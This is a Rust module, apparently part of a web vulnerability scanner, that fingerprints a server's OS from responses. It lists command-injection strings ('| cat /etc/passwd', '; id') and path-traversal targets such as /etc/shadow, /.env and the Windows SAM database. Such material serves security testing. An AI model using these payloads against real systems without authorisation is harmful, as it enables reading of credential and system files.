//! OS fingerprinting for command injection and path traversal.

/// Detected operating system from response patterns.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum OperatingSystem {
    Linux,
    Windows,
    MacOS,
    Unknown,
}

/// Detect OS from response body and headers.
pub fn detect_os(
    body: &str,
    headers: &std::collections::HashMap<String, String>,
) -> OperatingSystem {
    let body_lower = body.to_lowercase();

    // Check response headers
    let server = headers
        .get("server")
        .map(|s| s.to_lowercase())
        .unwrap_or_default();
    let powered_by = headers
        .get("x-powered-by")
        .map(|s| s.to_lowercase())
        .unwrap_or_default();

    // Windows indicators
    if body_lower.contains("microsoft")
        || body_lower.contains("windows")
        || body_lower.contains("iis")
        || body_lower.contains("asp.net")
        || server.contains("iis")
        || server.contains("microsoft")
        || powered_by.contains("asp.net")
        || body_lower.contains("volume in drive")
        || body_lower.contains("directory of ")
        || body_lower.contains("c:\\")
    {
        return OperatingSystem::Windows;
    }

    // Linux indicators
    if body_lower.contains("linux")
        || body_lower.contains("ubuntu")
        || body_lower.contains("debian")
        || body_lower.contains("centos")
        || body_lower.contains("red hat")
        || body_lower.contains("apache")
        || body_lower.contains("nginx")
        || body_lower.contains("/etc/passwd")
        || body_lower.contains("/var/www")
        || body_lower.contains("root:x:")
        || body_lower.contains("uid=")
    {
        return OperatingSystem::Linux;
    }

    // macOS indicators
    if body_lower.contains("macos")
        || body_lower.contains("darwin")
        || body_lower.contains("mac os")
        || body_lower.contains("/Library")
    {
        return OperatingSystem::MacOS;
    }

    OperatingSystem::Unknown
}

/// Get OS-specific command injection payloads.
pub fn get_os_payloads(os: OperatingSystem) -> Vec<(&'static str, &'static str, bool)> {
    match os {
        OperatingSystem::Linux => vec![
            ("| ls", "List directory", false),
            ("; ls", "List directory (semicolon)", false),
            ("| cat /etc/passwd", "Read passwd", false),
            ("; cat /etc/passwd", "Read passwd (semicolon)", false),
            ("| id", "User info", false),
            ("; id", "User info (semicolon)", false),
            ("| whoami", "Current user", false),
            ("; whoami", "Current user (semicolon)", false),
            ("| uname -a", "System info", false),
            ("; uname -a", "System info (semicolon)", false),
            ("| sleep 5", "Time-based blind", true),
            ("; sleep 5", "Time-based blind (semicolon)", true),
            ("| ping -c 5 127.0.0.1", "Ping delay", true),
        ],
        OperatingSystem::Windows => vec![
            ("| dir", "List directory", false),
            ("; dir", "List directory (semicolon)", false),
            ("| whoami", "Current user", false),
            ("; whoami", "Current user (semicolon)", false),
            ("| systeminfo", "System info", false),
            ("; systeminfo", "System info (semicolon)", false),
            ("| type C:\\Windows\\win.ini", "Read system file", false),
            ("| ping -n 5 127.0.0.1", "Ping delay", true),
            ("; ping -n 5 127.0.0.1", "Ping delay (semicolon)", true),
            ("| timeout 5", "Timeout", true),
        ],
        OperatingSystem::MacOS => vec![
            ("| ls", "List directory", false),
            ("; ls", "List directory (semicolon)", false),
            ("| cat /etc/passwd", "Read passwd", false),
            ("| id", "User info", false),
            ("| sw_vers", "macOS version", false),
            ("| sleep 5", "Time-based blind", true),
        ],
        OperatingSystem::Unknown => vec![
            ("| ls", "List directory (Unix)", false),
            ("; ls", "List directory (semicolon)", false),
            ("| dir", "List directory (Windows)", false),
            ("; dir", "List directory (semicolon, Windows)", false),
            ("| cat /etc/passwd", "Read passwd (Unix)", false),
            ("| type C:\\Windows\\win.ini", "Read file (Windows)", false),
            ("| sleep 5", "Time-based blind (Unix)", true),
            ("; sleep 5", "Time-based blind (semicolon, Unix)", true),
        ],
    }
}

/// Get path traversal payloads for a specific OS.
pub fn get_os_traversal_payloads(os: OperatingSystem) -> Vec<(&'static str, &'static str)> {
    match os {
        OperatingSystem::Linux => vec![
            ("../", "Single traversal"),
            ("../../", "Double traversal"),
            ("../../../", "Triple traversal"),
            ("/etc/passwd", "Absolute passwd"),
            ("/etc/shadow", "Absolute shadow"),
            ("/etc/hosts", "Absolute hosts"),
            ("/proc/self/environ", "Proc environ"),
            ("/proc/version", "Proc version"),
            ("/var/www/html", "Web root"),
            ("/.env", "Env file"),
            ("/.git/config", "Git config"),
            ("/.htaccess", "Apache config"),
        ],
        OperatingSystem::Windows => vec![
            ("..\\..\\", "Single traversal (Windows)"),
            ("..\\..\\..\\", "Double traversal (Windows)"),
            ("C:\\Windows\\win.ini", "Windows system file"),
            (
                "C:\\Windows\\System32\\drivers\\etc\\hosts",
                "Windows hosts",
            ),
            ("C:\\boot.ini", "Boot file"),
            ("C:\\Windows\\System32\\config\\SAM", "SAM database"),
        ],
        _ => vec![
            ("../", "Single traversal"),
            ("../../", "Double traversal"),
            ("/etc/passwd", "Absolute passwd (Unix)"),
            ("C:\\Windows\\win.ini", "Windows system file"),
        ],
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detect_os_linux() {
        let body = "root:x:0:0:root:/root:/bin/bash";
        let headers = std::collections::HashMap::new();
        assert_eq!(detect_os(body, &headers), OperatingSystem::Linux);
    }

    #[test]
    fn detect_os_windows() {
        let body = "Volume in drive C has no label";
        let headers = std::collections::HashMap::new();
        assert_eq!(detect_os(body, &headers), OperatingSystem::Windows);
    }

    #[test]
    fn detect_os_from_headers() {
        let body = "";
        let mut headers = std::collections::HashMap::new();
        headers.insert("server".to_string(), "Microsoft-IIS/10.0".to_string());
        assert_eq!(detect_os(body, &headers), OperatingSystem::Windows);
    }

    #[test]
    fn detect_os_unknown() {
        let body = "Hello world";
        let headers = std::collections::HashMap::new();
        assert_eq!(detect_os(body, &headers), OperatingSystem::Unknown);
    }

    #[test]
    fn get_os_payloads_linux_has_cat_passwd() {
        let payloads = get_os_payloads(OperatingSystem::Linux);
        assert!(payloads
            .iter()
            .any(|(p, _, _)| p.contains("cat /etc/passwd")));
    }

    #[test]
    fn get_os_payloads_windows_has_dir() {
        let payloads = get_os_payloads(OperatingSystem::Windows);
        assert!(payloads.iter().any(|(p, _, _)| p.contains("dir")));
    }

    #[test]
    fn get_os_payloads_unknown_includes_both() {
        let payloads = get_os_payloads(OperatingSystem::Unknown);
        assert!(payloads.iter().any(|(p, _, _)| p.contains("ls")));
        assert!(payloads.iter().any(|(p, _, _)| p.contains("dir")));
    }

    #[test]
    fn get_os_traversal_linux_has_passwd() {
        let payloads = get_os_traversal_payloads(OperatingSystem::Linux);
        assert!(payloads.iter().any(|(p, _)| p.contains("/etc/passwd")));
    }

    #[test]
    fn get_os_traversal_windows_has_win_ini() {
        let payloads = get_os_traversal_payloads(OperatingSystem::Windows);
        assert!(payloads.iter().any(|(p, _)| p.contains("win.ini")));
    }
}
